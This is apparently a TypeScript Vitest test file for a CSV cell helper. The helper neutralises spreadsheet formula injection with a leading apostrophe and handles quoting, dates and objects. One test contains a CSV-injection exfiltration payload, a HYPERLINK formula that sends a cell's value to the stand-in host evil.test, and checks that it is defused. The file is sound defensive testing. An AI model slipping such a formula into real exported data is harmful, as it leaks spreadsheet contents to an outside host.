import { describe, expect, it } from 'vitest'

import { CsvCell } from './csv-cell.js'

describe('CsvCell.text', () => {
  it.each(['=1+1', '+1', '-1', '@SUM(A1)', '\t=1', '\r=1'])(
    'neutralises the formula trigger in the text %j with a leading apostrophe',
    (text) => {
      expect(CsvCell.text(text).replace(/^"|"$/g, '')).toBe(`'${text}`)
    },
  )

  it('looks past leading spaces and tabs, and leaves a number with spaces alone', () => {
    expect(CsvCell.text('  =1+1')).toBe("'  =1+1")
    expect(CsvCell.text(' \t@SUM(A1)')).toBe("' \t@SUM(A1)")
    expect(CsvCell.text('  texto')).toBe('  texto')
  })

  it('looks past any leading whitespace, a line break and a non-breaking space included', () => {
    expect(CsvCell.text(' =1')).toBe("' =1")
    expect(CsvCell.text('\n=1')).toBe(`"'\n=1"`)
    expect(CsvCell.text('\u00a0@SUM(A1)')).toBe("'\u00a0@SUM(A1)")
  })

  it('neutralises the classic exfiltration payload before quoting it', () => {
    expect(CsvCell.text('=HYPERLINK("http://evil.test/?x="&A1,"ok")')).toBe(
      `"'=HYPERLINK(""http://evil.test/?x=""&A1,""ok"")"`,
    )
  })

  it('leaves a real number alone, so a negative still sums, but not the text that looks like one', () => {
    expect(CsvCell.text(-5)).toBe('-5')
    expect(CsvCell.text(3.14)).toBe('3.14')
    expect(CsvCell.text('-5')).toBe("'-5")
  })

  it('does not touch text that only has a trigger inside', () => {
    expect(CsvCell.text('a=b')).toBe('a=b')
    expect(CsvCell.text('2026-11-21')).toBe('2026-11-21')
  })

  it('quotes a cell with a comma, a quote or a line break, and doubles the quotes', () => {
    expect(CsvCell.text('a,b')).toBe('"a,b"')
    expect(CsvCell.text('diz "oi"')).toBe('"diz ""oi"""')
    expect(CsvCell.text('linha\nnova')).toBe('"linha\nnova"')
    expect(CsvCell.text('linha\rnova')).toBe('"linha\rnova"')
  })

  it('an empty cell is empty text, a date its ISO instant and an object its JSON', () => {
    expect(CsvCell.text(null)).toBe('')
    expect(CsvCell.text(undefined)).toBe('')
    expect(CsvCell.text(new Date('2026-11-21T10:00:00.000Z'))).toBe(
      '2026-11-21T10:00:00.000Z',
    )
    expect(CsvCell.text({ id: 1 })).toBe('"{""id"":1}"')
    expect(CsvCell.text(true)).toBe('true')
    expect(CsvCell.text(Symbol('x'))).toBe('')
  })
})

describe('CsvCell.table', () => {
  it('joins the cells with a comma and the rows with CRLF, without the BOM', () => {
    expect(
      CsvCell.table([
        ['Nome', 'Quantia'],
        ['=cmd', 12],
        ['Ana, Maria', -3],
      ]),
    ).toBe(`Nome,Quantia\r\n'=cmd,12\r\n"Ana, Maria",-3`)
  })

  it('the byte order mark is U+FEFF, the one UTF-8 writes as EF BB BF', () => {
    expect(CsvCell.BYTE_ORDER_MARK).toHaveLength(1)
    expect(CsvCell.BYTE_ORDER_MARK.charCodeAt(0)).toBe(0xfeff)
  })
})
